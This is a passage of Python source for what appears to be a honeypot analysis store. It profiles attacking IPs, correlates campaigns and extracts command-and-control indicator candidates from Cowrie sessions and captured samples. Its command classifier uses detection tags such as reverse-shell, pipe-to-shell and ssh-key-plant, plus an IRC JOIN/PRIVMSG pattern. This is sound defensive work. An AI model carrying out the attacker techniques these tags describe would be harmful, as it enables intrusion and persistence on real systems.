                country = str(geo.get("country") or geo.get("iso") or "").strip()
                if country:
                    countries[country] = countries.get(country, 0) + 1
            out.append({
                "hassh": item["hassh"], "sessions": item["sessions"],
                "sources": len(item["ips"]), "source_ips": source_ips[:10],
                "countries": [{"name": n, "sources": c} for n, c in sorted(countries.items(), key=lambda x: (-x[1], x[0]))[:5]],
                "services": [{"name": n, "count": c} for n, c in services[:5]],
                "clients": [{"name": n, "count": c} for n, c in clients[:5]],
                "first_seen": item["first_seen"], "last_seen": item["last_seen"],
                "latest_session": item["latest_session"],
            })
        out.sort(key=lambda x: (-x["sessions"], x["hassh"]))
        return {"fingerprints": out, "total": len(out), "hours": max(1, min(int(hours), 2160))}

    def attacker_sessions(self, ip: str, hours: int = 2160, limit: int = 100) -> dict:
        """Return a bounded session history for one exact source IP."""
        ip = str(ip or "").strip()
        if not ip or len(ip) > 64:
            return {"ip": ip, "sessions": [], "total": 0, "hours": max(1, min(int(hours), 2160))}
        hours = max(1, min(int(hours), 2160))
        limit = max(1, min(int(limit), 200))
        since = time.time() - hours * 3600
        with self.lock:
            rows = self.db.execute(
                "SELECT id, sensor, ip, port, proto, start, end, client, logins, commands, files, tags, score "
                "FROM sessions WHERE ip = ? AND start >= ? ORDER BY start DESC LIMIT ?",
                (ip, since, limit)).fetchall()
            total = self.db.execute(
                "SELECT COUNT(*) FROM sessions WHERE ip = ? AND start >= ?", (ip, since)).fetchone()[0]
        out = []
        for sid, sensor, source_ip, port, proto, start, end, client, logins, commands, files, tags, score in rows:
            lg = json.loads(logins or "[]")
            cm = json.loads(commands or "[]")
            fl = json.loads(files or "[]")
            geo = self.hp._geo(source_ip)
            out.append({"id": sid, "sensor": sensor, "ip": source_ip, "port": port, "proto": proto,
                        "start": start, "duration": round(max(0, end - start), 1), "client": client,
                        "logins": len(lg), "logged_in": any(x.get("ok") for x in lg),
                        "commands": len(cm), "files": len(fl), "tags": json.loads(tags or "[]"),
                        "score": max(0, min(100, int(score or 0))), "iso": geo.get("iso", ""),
                        "country": geo.get("country", ""), "city": geo.get("city", "")})
        return {"ip": ip, "sessions": out, "total": total, "hours": hours,
                "returned": len(out), "limit": limit}

    def attacker_profiles(self, hours: int = 2160, limit: int = 5000) -> dict:
        """Summarize observed behavior per source IP without claiming real-world identity."""
        hours = max(1, min(int(hours), 2160))
        since = time.time() - hours * 3600
        with self.lock:
            rows = self.db.execute(
                "SELECT id, ip, start, end, proto, port, client, hassh, logins, commands, files, tags, score "
                "FROM sessions WHERE start >= ? ORDER BY start DESC LIMIT 20000", (since,)).fetchall()

        grouped = {}
        for sid, ip, started, ended, proto, port, client, hassh, logins_json, commands_json, files_json, tags_json, score in rows:
            if not ip:
                continue
            item = grouped.setdefault(ip, {
                "ip": ip, "sessions": 0, "successful_logins": 0, "login_attempts": 0,
                "commands": 0, "files": 0, "scores": [], "services": {}, "usernames": {},
                "tags": {}, "clients": {}, "hassh": {}, "sample_hashes": set(),
                "first_seen": started, "last_seen": started, "latest_session": sid,
            })
            logins = json.loads(logins_json or "[]")
            commands = json.loads(commands_json or "[]")
            files = json.loads(files_json or "[]")
            tags = json.loads(tags_json or "[]")
            item["sessions"] += 1
            item["login_attempts"] += len(logins)
            item["successful_logins"] += sum(1 for entry in logins if isinstance(entry, dict) and entry.get("ok"))
            item["commands"] += len(commands)
            item["files"] += len(files)
            item["scores"].append(max(0, min(100, int(score or 0))))
            service = str(proto or "ssh").upper() + ":" + str(int(port or 0))
            item["services"][service] = item["services"].get(service, 0) + 1
            if client:
                item["clients"][client] = item["clients"].get(client, 0) + 1
            if hassh:
                item["hassh"][str(hassh).lower()] = item["hassh"].get(str(hassh).lower(), 0) + 1
            for entry in logins:
                if isinstance(entry, dict) and entry.get("u"):
                    name = str(entry["u"])[:64]
                    item["usernames"][name] = item["usernames"].get(name, 0) + 1
            for tag in set(tags) - {"logged-in"}:
                item["tags"][tag] = item["tags"].get(tag, 0) + 1
            for f in files:
                sha = str(f.get("sha256") or "").lower()
                if HEX64.match(sha):
                    item["sample_hashes"].add(sha)
            item["first_seen"] = min(item["first_seen"], started)
            item["last_seen"] = max(item["last_seen"], started)
            if started >= item["last_seen"]:
                item["latest_session"] = sid

        out = []
        for ip, item in grouped.items():
            geo = self.hp._geo(ip)
            scores = item["scores"]
            def top(mapping, key_name="name", cap=5):
                return [{key_name: name, "count": count} for name, count in
                        sorted(mapping.items(), key=lambda pair: (-pair[1], pair[0]))[:cap]]
            out.append({
                "ip": ip, "sessions": item["sessions"], "successful_logins": item["successful_logins"],
                "login_attempts": item["login_attempts"], "commands": item["commands"], "files": item["files"],
                "max_score": max(scores, default=0), "average_score": round(sum(scores) / len(scores), 1) if scores else 0,
                "services": top(item["services"]), "usernames": top(item["usernames"]),
                "tags": top(item["tags"]), "clients": top(item["clients"]), "hassh": top(item["hassh"]),
                "sample_hashes": sorted(item["sample_hashes"])[:10],
                "first_seen": item["first_seen"], "last_seen": item["last_seen"],
                "latest_session": item["latest_session"],
                "country": str(geo.get("country") or ""), "iso": str(geo.get("iso") or ""),
                "city": str(geo.get("city") or ""), "org": str(geo.get("org") or ""),
                "asn": geo.get("asn"),
            })
        out.sort(key=lambda row: (-row["max_score"], -row["sessions"], -row["last_seen"], row["ip"]))
        return {"profiles": out[:max(1, min(int(limit), 5000))], "total": len(out), "hours": hours,
                "note": "Profiles summarize observed source-IP activity. IP addresses can be shared, proxied, reassigned, or spoofed; they do not identify a person."}

    def campaigns(self, hours: int = 2160, limit: int = 100) -> dict:
        """Correlate observed sessions and samples by exact shared artifacts or behavior.

        Relationships are evidence links, not attribution: shared infrastructure or tooling does
        not prove that two source IPs have the same operator.
        """
        hours = max(1, min(int(hours), 2160))
        since = time.time() - hours * 3600
        with self.lock:
            sessions = self.db.execute(
                "SELECT id, ip, sensor, start, hassh, commands, files FROM sessions "
                "WHERE start >= ? ORDER BY start DESC LIMIT 20000", (since,)).fetchall()
            samples = self.db.execute(
                "SELECT sha256, ips, urls, analysis, last_seen FROM samples "
                "WHERE last_seen >= ? ORDER BY last_seen DESC LIMIT 500", (since,)).fetchall()

        groups = {}

        def add(kind, value, ip, started, session_id="", sha="", confidence="low", sensor=""):
            value = str(value or "").strip()
            ip = str(ip or "").strip()
            if not value or not ip:
                return
            if kind in ("Public IP", "Domain", "File transfer host") and _common_infra(value):
                return
            key = (kind, value)
            item = groups.setdefault(key, {"kind": kind, "value": value, "ips": set(),
                "sessions": set(), "samples": set(), "sensors": set(), "first_seen": started, "last_seen": started,
                "confidence": confidence})
            item["ips"].add(ip)
            if session_id:
                item["sessions"].add(session_id)
            if sha:
                item["samples"].add(sha)
            if sensor:
                item["sensors"].add(str(sensor))
            if started:
                item["first_seen"] = min(item["first_seen"], started)
                item["last_seen"] = max(item["last_seen"], started)
            if confidence == "high":
                item["confidence"] = "high"
            elif confidence == "moderate" and item["confidence"] == "low":
                item["confidence"] = "moderate"

        intel = self._intel_for((row[0], row[5]) for row in sessions)
        for sid, ip, sensor, started, hassh, commands_json, files_json in sessions:
            if hassh:
                add("SSH client fingerprint", hassh.lower(), ip, started, sid, confidence="moderate", sensor=sensor)
            files = json.loads(files_json or "[]")
            info = intel.get(sid) or {}
            iocs = info.get("iocs") or {}
            # A stable signature from classified command behavior, not sample hashes or incidental
            # command wording. Several non-generic behaviors are required before linking.
            behavior_tags = info.get("behavior") or []
            if len(behavior_tags) >= 2:
                add("Behavior pattern", ", ".join(behavior_tags), ip, started, sid,
                    confidence="moderate", sensor=sensor)
            for indicator in iocs.get("ips", []):
                add("Public IP", indicator, ip, started, sid, confidence="low", sensor=sensor)
            for indicator in iocs.get("domains", []):
                add("Domain", indicator, ip, started, sid, confidence="low", sensor=sensor)
            for indicator in iocs.get("irc_servers", []):
                add("IRC command-and-control", indicator, ip, started, sid, confidence="moderate", sensor=sensor)
            for indicator in iocs.get("irc_channels", []):
                add("IRC channel", indicator, ip, started, sid, confidence="low", sensor=sensor)
            for fingerprint in iocs.get("ssh_keys", []):
                add("SSH key fingerprint", fingerprint, ip, started, sid, confidence="high", sensor=sensor)
            for f in files:
                sha = str(f.get("sha256") or "").lower()
                if HEX64.match(sha):
                    add("Malware SHA-256", sha, ip, started, sid, sha, confidence="high", sensor=sensor)
                url = str(f.get("url") or "")
                host = re.sub(r"^\w+(?:\+\w+)?://([^/:]+).*", r"\1", url).lower()
                if host and host != url.lower():
                    add("File transfer host", host, ip, started, sid, sha, confidence="moderate", sensor=sensor)

        for sha, ips_json, urls_json, analysis_json, last_seen in samples:
            analysis = json.loads(analysis_json or "{}")
            sample_ips = set(json.loads(ips_json or "[]"))
            for ip in sample_ips:
                add("Malware SHA-256", sha, ip, last_seen, sha=sha, confidence="high")
                iocs = analysis.get("iocs") or {}
                for indicator in iocs.get("ips", []):
                    add("Public IP", indicator.get("value"), ip, last_seen, sha=sha, confidence="low")
                for indicator in iocs.get("domains", []):
                    add("Domain", indicator.get("value"), ip, last_seen, sha=sha, confidence="low")
                for indicator in iocs.get("irc_servers", []):
                    add("IRC command-and-control", indicator, ip, last_seen, sha=sha, confidence="moderate")
                for key_text in iocs.get("ssh_keys", []):
                    add("SSH key fingerprint", _ssh_key_fingerprint(key_text), ip, last_seen, sha=sha, confidence="high")
                for url in json.loads(urls_json or "[]"):
                    host = re.sub(r"^\w+(?:\+\w+)?://([^/:]+).*", r"\1", url).lower()
                    if host and host != url.lower():
                        add("File transfer host", host, ip, last_seen, sha=sha, confidence="moderate")

        out = []
        for item in groups.values():
            if len(item["ips"]) < 2:
                continue
            if item["kind"] == "SSH client fingerprint" and len(item["ips"]) >= COMMON_CLIENT_SOURCES:
                item["confidence"] = "low"
            out.append({
                "kind": item["kind"], "value": item["value"], "confidence": item["confidence"],
                "sources": len(item["ips"]), "source_ips": sorted(item["ips"])[:30],
                "sensors": sorted(item["sensors"]),
                "sessions": len(item["sessions"]), "session_ids": sorted(item["sessions"])[:20],
                "samples": len(item["samples"]), "sample_hashes": sorted(item["samples"])[:10],
                "first_seen": item["first_seen"], "last_seen": item["last_seen"],
            })
        out.sort(key=lambda x: (-x["sources"], -x["sessions"], -x["samples"], x["kind"], x["value"]))
        return {"campaigns": out[:max(1, min(int(limit), 200))], "total": len(out), "hours": hours,
                "note": "Correlations show shared observable evidence; they do not prove a common operator or campaign."}

    def ip_activity(self, ip: str, hours: int = 2160) -> dict | None:
        """Everything the analysis store knows about one source address: its sessions, SSH client fingerprints,
        captured files, the latest session as an ordered sequence, and the campaign links it belongs to."""
        since = time.time() - hours * 3600
        with self.lock:
            rows = self.db.execute("SELECT id, start, proto, port, hassh, commands, files, tags, score, logins FROM sessions "
                                   "WHERE ip = ? AND start >= ? ORDER BY start DESC LIMIT 50", (ip, since)).fetchall()
        if not rows:
            return None
        sessions, hassh, hashes = [], collections.Counter(), {}
        logged_in, cmd_total, pick = False, 0, None
        for sid, start, proto, port, hs, cmds_json, files_json, tags_json, score, logins_json in rows:
            cmds, files = json.loads(cmds_json or "[]"), json.loads(files_json or "[]")
            ok = any(isinstance(x, dict) and x.get("ok") for x in json.loads(logins_json or "[]"))
            logged_in |= ok
            cmd_total += len(cmds)
            if hs:
                hassh[str(hs).lower()] += 1
            for f in files:
                sha = str(f.get("sha256") or "").lower()
                if HEX64.match(sha):
                    hashes.setdefault(sha, str(f.get("name") or "")[:80])
            sessions.append({"id": sid, "start": start, "proto": proto, "port": port, "score": score or 0,
                             "commands": len(cmds), "files": len(files), "logged_in": ok,
                             "tags": [t for t in json.loads(tags_json or "[]") if t != "logged-in"][:6]})
            if pick is None and (cmds or ok):
                pick = sid                       # the newest session that actually did something
        sequence = []
        detail = self.session(pick or rows[0][0])
        if detail:
            sequence = [{"stage": x["stage"], "summary": x["summary"], "evidence": x.get("evidence", "")[:160]}
                        for x in detail.get("timeline", [])[:24]]
        links = []
        try:
            for c in self.campaigns(hours)["campaigns"]:
                if ip in c["source_ips"]:
                    links.append({"kind": c["kind"], "value": c["value"], "sources": c["sources"],
                                  "confidence": c["confidence"], "others": [x for x in c["source_ips"] if x != ip][:5]})
        except Exception:
            log.debug("campaign lookup skipped", exc_info=True)
        return {"sessions": sessions[:8], "total": len(rows), "logged_in": logged_in, "commands": cmd_total,
                "hassh": [{"value": k, "count": v} for k, v in hassh.most_common(3)],
                "samples": [{"sha256": k, "name": v} for k, v in list(hashes.items())[:6]],
                "sequence": sequence, "sequence_session": pick or rows[0][0], "campaigns": links[:8]}

    def ip_evidence(self, ip: str, hours: int = 2160) -> dict:
        """Complete stored Cowrie evidence for an AI investigation; not used by the Threat Map UI."""
        with self.lock:
            rows = self.db.execute(
                "SELECT id, files FROM sessions WHERE ip = ? ORDER BY start DESC",
                (ip,)).fetchall()
        sessions = []
        hashes = set()
        for sid, files_json in rows:
            record = self.session(sid)
            if record:
                sessions.append(record)
            for item in json.loads(files_json or "[]"):
                sha = str(item.get("sha256") or "").lower() if isinstance(item, dict) else ""
                if HEX64.match(sha):
                    hashes.add(sha)
        samples = []
        for sha in sorted(hashes):
            record = self.sample(sha, scan_yara=False)
            if record:
                samples.append(record)
        return {"evidence_sessions": sessions, "sample_evidence": samples,
                "session_count": len(sessions), "sample_count": len(samples)}

    def evidence_size(self) -> dict:
        """Estimate retained session and sample payload size using aggregate SQL, not row materialization."""
        with self.lock:
            session_count, session_bytes = self.db.execute(
                "SELECT COUNT(*), COALESCE(SUM(LENGTH(CAST(COALESCE(logins,'') AS BLOB)) + LENGTH(CAST(COALESCE(commands,'') AS BLOB)) + "
                "LENGTH(CAST(COALESCE(files,'') AS BLOB)) + LENGTH(CAST(COALESCE(tags,'') AS BLOB)) + LENGTH(CAST(COALESCE(client,'') AS BLOB)) + 256), 0) "
                "FROM sessions"
            ).fetchone()
            sample_count, sample_bytes = self.db.execute(
                "SELECT COUNT(*), COALESCE(SUM(LENGTH(CAST(COALESCE(analysis,'') AS BLOB)) + LENGTH(CAST(COALESCE(ips,'') AS BLOB)) + "
                "LENGTH(CAST(COALESCE(urls,'') AS BLOB)) + LENGTH(CAST(COALESCE(names,'') AS BLOB)) + 256), 0) FROM samples"
            ).fetchone()
        runtime_bytes = 0
        telemetry = getattr(getattr(self, "nm", None), "runtime_telemetry", None)
        if telemetry:
            if not hasattr(telemetry, "evidence_size"):
                raise RuntimeError("Runtime telemetry does not support safe evidence-size preflight.")
            runtime_bytes = int(telemetry.evidence_size().get("estimated_bytes", 0))
        return {"sessions": int(session_count or 0), "samples": int(sample_count or 0),
                "estimated_bytes": int(session_bytes or 0) + int(sample_bytes or 0) + runtime_bytes}

    def evidence(self) -> dict:
        """All retained Cowrie evidence, read in bounded pages without one session query per row."""
        sessions, hashes = [], set()
        page_size = 200
        last_start, last_id = None, None
        while True:
            with self.lock:
                if last_start is None:
                    rows = self.db.execute(
                        "SELECT id, sensor, ip, port, proto, start, end, client, hassh, logins, commands, files, tags, score "
                        "FROM sessions ORDER BY start DESC, id DESC LIMIT ?", (page_size,)).fetchall()
                else:
                    rows = self.db.execute(
                        "SELECT id, sensor, ip, port, proto, start, end, client, hassh, logins, commands, files, tags, score "
                        "FROM sessions WHERE start < ? OR (start = ? AND id < ?) "
                        "ORDER BY start DESC, id DESC LIMIT ?", (last_start, last_start, last_id, page_size)).fetchall()
            if not rows:
                break

            page_hashes = set()
            for row in rows:
                for item in json.loads(row[11] or "[]"):
                    sha = str(item.get("sha256") or "").lower() if isinstance(item, dict) else ""
                    if HEX64.fullmatch(sha):
                        page_hashes.add(sha)
                        hashes.add(sha)
            # Resolve all file metadata for this page in one query rather than one query per session/file.
            sample_meta = {}
            ordered_hashes = sorted(page_hashes)
            for start in range(0, len(ordered_hashes), 500):
                batch = ordered_hashes[start:start + 500]
                if not batch:
                    continue
                marks = ",".join("?" for _ in batch)
                with self.lock:
                    found = self.db.execute(
                        f"SELECT sha256, type, size FROM samples WHERE sha256 IN ({marks})", batch).fetchall()
                sample_meta.update({sha: (typ, size) for sha, typ, size in found})

            for row in rows:
                (sid, sensor, ip, port, proto, started, ended, client, hassh,
                 logins_json, commands_json, files_json, tags_json, score) = row
                logins = json.loads(logins_json or "[]")
                commands_raw = json.loads(commands_json or "[]")
                files = json.loads(files_json or "[]")
                tags = json.loads(tags_json or "[]")
                duration = round(max(0, ended - started), 1)
                command_analysis = analyze_commands(commands_raw)
                intelligence = analyze_attack_intelligence(commands_raw, logins, files, duration)
                timeline = [{"sequence": 1, "kind": "session", "stage": "Initial access",
                             "summary": f"Connection opened to {str(proto).upper()}:{port}", "evidence": ""}]
                for login in logins:
                    timeline.append({"sequence": len(timeline) + 1, "kind": "login", "stage": "Initial access",
                                     "summary": ("Accepted" if login.get("ok") else "Attempted") + " login for " +
                                                (login.get("u") or "unknown user"), "evidence": ""})
                for command in commands_raw:
                    command_tags = classify_command(command)
                    stage = ("Command and control" if re.search(r"\b(?:JOIN\s+#[\w.-]+|PRIVMSG)\b", command, re.I) else
                             "Persistence" if any(t.startswith("persistence") or t == "ssh-key-plant" for t in command_tags) else
                             "Defense evasion" if any(t in command_tags for t in ("disable-defenses", "cover-tracks", "deletes-files")) else
                             "Execution" if any(t in command_tags for t in ("run-dropped-file", "reverse-shell")) else
                             "File permission change" if "make-executable" in command_tags else
                             "Delivery" if any(t in command_tags for t in ("download", "pipe-to-shell")) else
                             "Reconnaissance" if any(t.startswith("recon") or t == "ssh-scan" for t in command_tags) else "Activity")
                    labels = [TAG_INFO[t]["label"] for t in command_tags if t in TAG_INFO]
                    timeline.append({"sequence": len(timeline) + 1, "kind": "command", "stage": stage,
                                     "summary": "; ".join(labels) if labels else "Command entered",
                                     "evidence": command[:240]})
                for item in files:
                    sha = str(item.get("sha256") or "").lower()
                    meta = sample_meta.get(sha)
                    item["known"] = bool(meta)
                    item["type"], item["size"] = meta if meta else ("", 0)
                    item["url_defanged"] = defang(item["url"]) if item.get("url") else ""
                    timeline.append({"sequence": len(timeline) + 1, "kind": "file", "stage": "Delivery",
                                     "summary": ("Uploaded " if item.get("dir") == "upload" else "Downloaded ") +
                                                str(item.get("name") or sha[:16]),
                                     "evidence": sha})
                geo = self.hp._geo(ip)
                sessions.append({
                    "id": sid, "sensor": sensor, "ip": ip, "port": port, "proto": proto,
                    "start": started, "duration": duration, "client": client, "hassh": hassh,
                    "logins": logins, "commands": command_analysis["commands"],
                    "iocs": command_analysis["iocs"], "ai_attack_intelligence": intelligence,
                    "timeline": timeline,
                    "timeline_note": "Sequence is reconstructed from available session fields; exact cross-event ordering and per-command timestamps were not supplied.",
                    "decoded": decoded_view("\n".join(commands_raw)), "files": files, "tags": tags,
                    "score": score, "tag_info": TAG_INFO,
                    **{k: geo[k] for k in ("iso", "country", "city", "org", "asn") if k in geo},
                })
            last_start, last_id = rows[-1][5], rows[-1][0]
            if len(rows) < page_size:
                break

        samples, runtime = [], {}
        telemetry = getattr(self.nm, "runtime_telemetry", None)
        for sha in sorted(hashes):
            record = self.sample(sha, scan_yara=False)
            if record:
                samples.append(record)
            if telemetry:
                try:
                    runtime[sha] = telemetry.events_for_sample(sha, limit=None)
                except Exception:
                    log.debug("runtime evidence unavailable for %s", sha, exc_info=True)
        return {"session_records": sessions, "session_count": len(sessions),
                "samples": samples, "runtime_events_by_sample": runtime}

    def sessions(self, hours: int = 168, limit: int = 100) -> dict:
        since = time.time() - hours * 3600
        with self.lock:
            rows = self.db.execute("SELECT id, sensor, ip, port, proto, start, end, client, logins, commands, files, tags, score "
                                   "FROM sessions WHERE start >= ? ORDER BY start DESC LIMIT ?", (since, limit)).fetchall()
            total = self.db.execute("SELECT COUNT(*) FROM sessions WHERE start >= ?", (since,)).fetchone()[0]
        out = []
        for sid, sensor, ip, port, proto, start, end, client, logins, cmds, files, tags, score in rows:
            lg, cm, fl = json.loads(logins or "[]"), json.loads(cmds or "[]"), json.loads(files or "[]")
            g = self.hp._geo(ip)
            own = self._own(ip)
            tg = json.loads(tags or "[]")
            if own and "lanpulse-scan" not in tg:
                tg.insert(0, "lanpulse-scan")       # sessions stored before 1.39.58 get the label too
            out.append({"id": sid, "sensor": sensor, "ip": ip, "port": port, "proto": proto, "start": start,
                        "duration": round(max(0, end - start), 1), "client": client, "logins": len(lg),
                        "logged_in": any(x.get("ok") for x in lg), "commands": len(cm), "files": len(fl),
                        "tags": tg, "score": score, "own": own,
                        "iso": g["iso"], "country": g["country"], "city": g["city"]})
        return {"sessions": out, "total": total, "hours": hours, "tag_info": TAG_INFO}

    def session(self, sid: str) -> dict | None:
        with self.lock:
            r = self.db.execute("SELECT id, sensor, ip, port, proto, start, end, client, hassh, logins, commands, files, tags, score "
                                "FROM sessions WHERE id=?", (sid,)).fetchone()
        if not r:
            return None
        sid, sensor, ip, port, proto, start, end, client, hassh, logins, cmds, files, tags, score = r
        cmds = json.loads(cmds or "[]")
        ca = analyze_commands(cmds)
        files = json.loads(files or "[]")
        logins_data = json.loads(logins or "[]")
        intelligence = analyze_attack_intelligence(cmds, logins_data, files, max(0, end - start))
        timeline = [{"sequence": 1, "kind": "session", "stage": "Initial access",
                     "summary": f"Connection opened to {str(proto).upper()}:{port}", "evidence": ""}]
        for login in logins_data:
            timeline.append({"sequence": len(timeline) + 1, "kind": "login", "stage": "Initial access",
                             "summary": ("Accepted" if login.get("ok") else "Attempted") + " login for " +
                                        (login.get("u") or "unknown user"), "evidence": ""})
        for index, command in enumerate(cmds):
            tags_for_command = classify_command(command)
            stage = ("Command and control" if re.search(r"\b(?:JOIN\s+#[\w.-]+|PRIVMSG)\b", command, re.I) else
                     "Persistence" if any(t.startswith("persistence") or t == "ssh-key-plant" for t in tags_for_command) else
                     "Defense evasion" if any(t in tags_for_command for t in ("disable-defenses", "cover-tracks", "deletes-files")) else
                     "Execution" if any(t in tags_for_command for t in ("run-dropped-file", "reverse-shell")) else
                     "File permission change" if "make-executable" in tags_for_command else
                     "Delivery" if any(t in tags_for_command for t in ("download", "pipe-to-shell")) else
                     "Reconnaissance" if any(t.startswith("recon") or t == "ssh-scan" for t in tags_for_command) else
                     "Activity")
            labels = [TAG_INFO[t]["label"] for t in tags_for_command if t in TAG_INFO]
            timeline.append({"sequence": len(timeline) + 1, "kind": "command", "stage": stage,
                             "summary": "; ".join(labels) if labels else "Command entered",
                             "evidence": command[:240]})
        for f in files:
            timeline.append({"sequence": len(timeline) + 1, "kind": "file",
                             "stage": "Delivery", "summary": ("Uploaded " if f.get("dir") == "upload" else "Downloaded ") +
                             str(f.get("name") or f.get("sha256", "")[:16]),
                             "evidence": str(f.get("sha256") or "")})
        for f in files:
            with self.lock:
                s = self.db.execute("SELECT type, size FROM samples WHERE sha256=?", (f["sha256"],)).fetchone()
            f["known"] = bool(s)
            f["type"], f["size"] = (s[0], s[1]) if s else ("", 0)
            f["url_defanged"] = defang(f["url"]) if f.get("url") else ""
        return {"id": sid, "sensor": sensor, "ip": ip, "port": port, "proto": proto, "start": start,
                "duration": round(max(0, end - start), 1), "client": client, "hassh": hassh,
                "logins": logins_data, "commands": ca["commands"], "iocs": ca["iocs"],
                "ai_attack_intelligence": intelligence, "timeline": timeline,
                "decoded": decoded_view("\n".join(cmds)),
                "deobfuscation": _session_deobfuscation(cmds),
                "timeline_note": "Sequence is reconstructed from available session fields; exact cross-event ordering and per-command timestamps were not supplied.",
                "files": files, "tags": json.loads(tags or "[]"), "score": score, "tag_info": TAG_INFO,
                **{k: v for k, v in self.hp._geo(ip).items() if k in ("iso", "country", "city", "org", "asn")}}


    def c2_intelligence(self, hours: int = 2160, limit: int = 300) -> dict:
        """Aggregate C2-like indicators from recorded commands and static sample analysis.

        These are leads only: Cowrie command text is what a visitor submitted, not proof it ran,
        and strings embedded in a captured file do not prove a network connection occurred.
        Runtime telemetry is returned separately as sample-linked network observations; it
        records activity, but does not automatically classify a destination as C2.
        """
        hours = max(1, min(int(hours), 2160))
        limit = max(1, min(int(limit), 500))
        since = time.time() - hours * 3600
        with self.lock:
            sessions = self.db.execute(
                "SELECT id, ip, start, commands FROM sessions "
                "WHERE start >= ? AND commands IS NOT NULL AND commands NOT IN ('', '[]', 'null') "
                "ORDER BY start DESC LIMIT 20000", (since,)).fetchall()
            samples = self.db.execute(
                "SELECT sha256, first_seen, last_seen, analysis FROM samples "
                "WHERE last_seen >= ? AND analysis IS NOT NULL AND analysis NOT IN ('', '{}', 'null') "
                "ORDER BY last_seen DESC LIMIT 2000", (since,)).fetchall()

        grouped = {}

        def add(kind, value, source, timestamp, context="", session_id="", source_ip="", sample_sha=""):
            value = str(value or "").strip()
            if not value or len(value) > 512 or _common_infra(value):
                return
            key = (kind, value.lower() if kind in ("domain", "irc_server") else value)
            row = grouped.setdefault(key, {
                "kind": kind, "value": value, "first_seen": timestamp, "last_seen": timestamp,
                "evidence_count": 0, "sources": set(), "source_ips": set(),
                "sessions": set(), "samples": set(), "evidence": []
            })
            if timestamp:
                row["first_seen"] = min(row["first_seen"] or timestamp, timestamp)
                row["last_seen"] = max(row["last_seen"] or timestamp, timestamp)
            row["evidence_count"] += 1
            row["sources"].add(source)
            if source_ip:
                row["source_ips"].add(source_ip)
            if session_id:
                row["sessions"].add(session_id)
            if sample_sha:
                row["samples"].add(sample_sha)
            if len(row["evidence"]) < 6:
                row["evidence"].append({
                    "source": source, "timestamp": timestamp, "context": str(context or "")[:240],
                    "session_id": session_id, "source_ip": source_ip, "sample_sha256": sample_sha
                })

        def consume_iocs(iocs, source, timestamp, context="", session_id="", source_ip="", sample_sha=""):
            if not isinstance(iocs, dict):
                return
            for kind, field in (("url", "urls"), ("ip", "ips"), ("domain", "domains"),
                                ("irc_server", "irc_servers")):
                for item in iocs.get(field, []) or []:
                    value = item.get("value") if isinstance(item, dict) else item
                    if not value:
                        continue
                    add(kind, value, source, timestamp, context, session_id, source_ip, sample_sha)
                    if kind == "url":
                        try:
                            host = urllib.parse.urlsplit(str(value)).hostname or ""
                        except ValueError:          # attacker text such as "http://[abc" is not a valid URL
                            host = ""
                        if host:
                            try:
                                ipaddress.ip_address(host)
                            except ValueError:
                                if not _common_infra(host) and "." in host:
                                    add("domain", host.lower(), source + " URL host", timestamp, context,
                                        session_id, source_ip, sample_sha)
                            else:
                                if _public_ip(host):
                                    add("ip", host, source + " URL host", timestamp, context,
                                        session_id, source_ip, sample_sha)

        intel = self._intel_for((row[0], row[3]) for row in sessions)
        for sid, ip, started, _raw in sessions:
            for text, iocs in (intel.get(sid) or {}).get("c2", []):
                consume_iocs(iocs, "session command", started, text, sid, ip)

        for sha, first, last, raw_analysis in samples:
            try:
                analysis = json.loads(raw_analysis or "{}")
            except (TypeError, ValueError):
                analysis = {}
            if not isinstance(analysis, dict):
                continue
            consume_iocs(analysis.get("iocs"), "captured-file static analysis", last or first,
                         "Indicator extracted from captured file; file was not executed.",
                         sample_sha=sha)

        runtime_observations = []
        nm = getattr(self, "nm", None)  # unit tests and offline analysis may construct this helper without the app
        runtime_store = getattr(nm, "runtime_telemetry", None)
        runtime_access = bool(getattr(getattr(nm, "auth", None), "enabled", False))
        if runtime_store is not None and runtime_access:
            try:
                runtime_observations = runtime_store.events_since(since, limit=1000)
            except Exception:
                log.warning("runtime telemetry lookup failed", exc_info=True)
                runtime_observations = []
        if runtime_store is None:
            confirmation_note = "Runtime telemetry is not initialized in this analysis context; extracted indicators remain candidates."
        elif not runtime_access:
            confirmation_note = "Runtime observations are hidden until a LanPulse dashboard login is configured."
        else:
            confirmation_note = (
                "Runtime observations record network activity during a sample run. They do not by themselves prove command-and-control; "
                "correlate destinations, timing, protocol, and sample behavior before classifying an endpoint as C2."
            )

        candidates = []
        for row in grouped.values():
            candidates.append({
                **row,
                "sources": sorted(row["sources"]), "source_ips": sorted(row["source_ips"]),
                "sessions": sorted(row["sessions"]), "samples": sorted(row["samples"]),
                "evidence": row["evidence"], "confidence": "candidate",
                "assessment": "Indicator found in recorded command text or static file content; no phone-home connection is confirmed."
            })
        candidates.sort(key=lambda x: (-x["evidence_count"], -float(x["last_seen"] or 0), x["kind"], x["value"]))
        return {
            "hours": hours, "candidates": candidates[:limit], "total_candidates": len(candidates),
            "runtime_observations": runtime_observations, "runtime_observation_count": len(runtime_observations),
            # Raw network observations are not automatically classified as command-and-control.
            "confirmed_connections": [], "confirmed_count": 0,
            "confirmation_note": confirmation_note,
            "attribution_note": "Indicators, malware-family matches, hosting networks and source IPs do not identify the malware author or operator."
        }

    def sample_exists(self, sha: str) -> bool:
        """Check the local sample index without running static analysis or external lookups."""
        sha = str(sha or "").lower()
        if not HEX64.match(sha):
            return False
        with self.lock:
            return self.db.execute("SELECT 1 FROM samples WHERE sha256=?", (sha,)).fetchone() is not None

    def sample_kind(self, sha: str) -> str:
        with self.lock:
            row = self.db.execute("SELECT kind FROM samples WHERE sha256=?", (str(sha or "").lower(),)).fetchone()
        return str(row[0] or "") if row else ""

    def samples(self, limit: int = 100) -> dict:
        with self.lock:
            rows = self.db.execute("SELECT sha256, size, kind, type, first_seen, last_seen, seen, analysis, names FROM samples "
                                   "ORDER BY last_seen DESC LIMIT ?", (limit,)).fetchall()
            total = self.db.execute("SELECT COUNT(*) FROM samples").fetchone()[0]
        out = []
        for sha, size, kind, typ, first, last, seen, an, names in rows:
            a = json.loads(an or "{}")
            try:
                nl = [str(n) for n in json.loads(names or "[]") if n]
            except ValueError:
                nl = []
            y = a.get("yara") if isinstance(a.get("yara"), dict) else {}
            out.append({"sha256": sha, "size": size, "kind": kind, "type": typ, "first_seen": first, "last_seen": last,
                        "seen": seen, "families": a.get("families", []), "tags": a.get("tags", []), "score": a.get("score", 0),
                        "name": (nl[0].rstrip("/").rsplit("/", 1)[-1][:120] if nl else ""),
                        "yara_status": y.get("scan_status", "pending"), "yara_match_count": len(y.get("matches") or []),
